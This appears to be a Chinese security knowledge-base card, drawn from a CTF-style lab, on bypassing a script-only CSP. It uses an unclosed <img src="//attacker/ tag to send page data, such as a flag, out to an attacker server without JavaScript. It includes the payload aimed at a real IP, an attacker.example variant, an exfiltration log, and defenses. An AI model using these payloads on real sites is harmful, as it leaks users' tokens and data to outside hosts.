---
id: web-generic-xss-csp-img-src-star-dangling-img-exfil
title: 严格 CSP 禁止内联脚本但 img-src 允许外部源：未闭合 <img src="//attacker/ 悬挂吞入后续 HTML，页面数据随图片请求无 JS 外带
type: scenario
domain: web
path: web/generic/xss
technique: csp-img-src-dangling-markup-exfil
tags:
- xss
- csp
- csp-bypass
- dangling-markup
- html-parser
- exfiltration
- img-src
- cookie
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1208
  verified_at: '2026-12-14T03:05:39+08:00'
  notes: 已对照原文全文与全部 14 张图片核对：CSP default-src self; script-src self; img-src *; 下注入未闭合 img src=//118.25.14.40:8200/cookie/，view-source 显示后续 h1 flag 被吞入 src，攻击日志 GET /cookie/%3Ch1%3Eflag%7B...%7D%3C/h1%3E 与卡内一致。dedup 最高候选 web-generic-xss-meta-csp-dangling-markup-bypass 余弦 0.9914 判 duplicate，核对后非同链：该卡用悬空 img 吞掉 meta CSP 标签使 CSP 失效后执行 XSS，本卡是 script-src self 禁内联时用悬空 img 把后续 HTML 数据吞入 src 无 JS 外带，触发条件与 sink 均不同，并列保留成立。无 source 字段、无比赛名，原文无版本未填 affected_versions。
url: /docs/web/generic/xss/web-generic-xss-csp-img-src-star-dangling-img-exfil/
draft: false
kb_aliases:
- CSP img-src * 悬挂标记外带
- 未闭合 img 标签外带数据
- dangling markup 数据外带
- 无 JS 外带 CSP
- img src 吞入 flag
---

## 一句话结论

当页面存在 HTML 注入点但 CSP 禁止内联脚本（如 `script-src 'self'`），而 `img-src` 允许外部源（`img-src *` 或包含攻击者域）时，注入未闭合的 `<img src="//attacker.example/cookie/`（双引号不闭合）会让 HTML 解析器把注入点之后直到下一个双引号的页面内容（如 `<h1>flag{...}</h1>`）全部吞进 `src` 属性值，浏览器随后按该 URL 发起图片 GET 请求，敏感数据无需任何 JavaScript 即被带到攻击者服务器。

## 原理

- **HTML 解析器的悬挂属性**：`src="` 开启的属性值在遇到下一个双引号前不会结束，期间所有文本（包括后续标签的尖括号与文本）都被当作属性值内容，这是"悬挂标记（dangling markup）"的解析器行为。
- **CSP 只挡脚本不挡解析**：`script-src 'self'` 禁止内联脚本执行，但 HTML 注入点本身仍会产生任意标签；`img-src *`（或宽泛白名单）允许向任意源加载图片，浏览器解析到该 img 元素后立即发起 GET 请求，URL 的 path/query 即携带被吞入的后续 HTML 数据。
- **无需 JS 即可外带**：整个过程不依赖脚本执行，因此 CSP 的脚本限制形同虚设；被吞入的数据在 URL 中通常是 URL 编码形式，攻击者从访问日志解码即得明文。
- **为什么能吞到敏感数据**：注入点之后紧跟的页面内容（如 `<h1>flag{...}</h1><h2 id="...">`）中，第一个双引号通常出现在后续标签的属性里，于是从注入点到该引号之间的全部文本（含 flag）都进入 `src`。
- **原文实测**：页面 CSP 为 `default-src 'self'; script-src 'self'; img-src *;`，注入 `<img src="//118.25.14.40:8200/cookie/` 后，view-source 显示 `<img src="//118.25.14.40:8200/cookie/<h1>flag{XXXXXXXXXXXXXX}</h1>`，攻击者日志收到 `GET /cookie/%3Ch1%3Eflag%7B...%7D%3C/h1%3E...`，flag 完整带出。

## 触发条件

- 存在 HTML 注入点，可插入标签/属性且双引号未被服务端转义或过滤。
- CSP 的 `img-src` 允许攻击者域（`*`、`https:` 或宽泛白名单）；若为 `img-src 'self'` 则图片请求被 CSP 拦截，该手法失效。
- 页面无内联脚本执行能力（`script-src 'self'` 等），否则可直接用 JS 外带，无需悬挂标记。
- 注入点之后、下一个双引号之前存在敏感数据（token、flag、个人信息等），或数据可通过后续标签结构被吞入。

## 利用步骤

1. 确认注入点可注入 HTML 且引号可控；查看响应 CSP 的 `img-src` 是否允许外部源。
2. 注入未闭合的图片标签：`<img src="//attacker.example/cookie/`（不要闭合双引号）。
3. 浏览器解析页面时把注入点之后的 HTML 吞入 `src`，并立即向 `attacker.example` 发起 GET 请求，路径携带被吞数据。
4. 在攻击者访问日志中提取 URL 编码的数据并解码；必要时把注入点放在敏感数据之前（如留言、资料字段回显位置）。

## PoC

注入 payload（双引号故意不闭合）：

```html
<img src="//118.25.14.40:8200/cookie/
```

原文页面（含 `CSP` 头与敏感数据）在注入后的解析结果：

```html
Your GET content:<img src="//118.25.14.40:8200/cookie/<h1>flag{XXXXXXXXXXXXXX}</h1>
<h2 id="id">3</h2>
```

攻击者访问日志（URL 编码后的 flag 出现在请求路径中）：

```text
GET /cookie/%3Ch1%3Eflag%7BXXXXXXXXXXXXXXXX%7D%3C/h1%3E%3Ch2%20id= HTTP/1.1
Referer: http://127.0.0.1/csp/safe.php?cl4y=%3Cimg%20src=%22//118.25.14.40:8200/cookie/
```

## 变体与关联

- **变体**：单引号 `src='` 与双引号同理；`<table background='//attacker?` 等会发起资源请求的属性也可用（`button background` 在 Chrome 不触发请求，见关联卡实测）；`<link rel=preload href=`、`<video poster=` 等亦可作为外带载体。
- **变体**：不直接外带数据、而是吞入 CSRF token 经 `<base target>` + `window.name` 传递给攻击者页面的路线见 [[web-generic-xss-csp-dangling-markup-base-target-window-name-csrf]]（该文 lab 的 `img-src 'self'` 拦截了 img 悬挂，本卡是其 `img-src *` 时可直接外带的补充）。
- **关联**：用未闭合 `img src="` 吞掉 meta CSP 标签使其失效的路线见 [[web-generic-xss-meta-csp-dangling-markup-bypass]]（目标不同：本卡外带数据，该卡关闭 CSP 后执行 XSS）。
- **边界**：`img-src 'self'`/精确白名单、服务端转义双引号或过滤未闭合标签、敏感数据位于注入点之前、浏览器因 CSP 拦截不发起 img 请求时失效；现代浏览器对部分属性（如 button background）不发请求，需选可加载资源的标签。

## 检测与防御

- **防御**：CSP 的 `img-src` 收紧为 `'self'` 或精确白名单（不要用 `*`）；对用户输入做 HTML 实体编码（尤其是引号），使用白名单净化器或 Trusted Types 从根上消除 HTML 注入点。
- **检测**：出站图片请求 URL 中出现 HTML 标签/引号等异常编码（如 `%3Ch1%3E`、`%22`）；页面源码出现未闭合的 img/link 等标签；访问日志中 Referer 指向含注入参数的页面。
